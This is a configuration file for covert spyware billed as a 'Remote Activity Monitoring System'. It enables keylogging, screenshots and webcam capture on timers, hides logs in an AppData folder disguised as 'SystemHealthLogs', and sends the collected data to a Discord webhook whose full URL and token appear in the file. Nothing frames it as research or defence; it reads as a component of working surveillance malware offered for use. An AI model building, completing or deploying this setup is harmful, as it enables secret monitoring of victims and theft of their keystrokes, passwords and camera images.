# Configuration for Remote Activity Monitoring System

# REPLACE THIS with your own Discord Webhook URL
WEBHOOK_URL = "https://discord.com/api/webhooks/1495520082200100918/G_ztdw5xsKrEaAZhyu15Kzz7gKNDsiy98j3NAGKD8JqBP_fc6wsvs3AO1NwKOQi2PTkt"

# Intervals (seconds)
KEYLOG_INTERVAL = 30
SCREENSHOT_INTERVAL = 30
WEBCAM_INTERVAL = 60
SYNC_INTERVAL = 600  # Check for internet every 10 minutes

# Feature Toggles
ENABLE_KEYLOGGER = True
ENABLE_SCREENSHOT = True
ENABLE_CAMERA = True

# Storage Settings
STORAGE_DIR = "SystemHealthLogs"  # Name of hidden folder in AppData
MAX_KEYLOG_BUFFER = 100
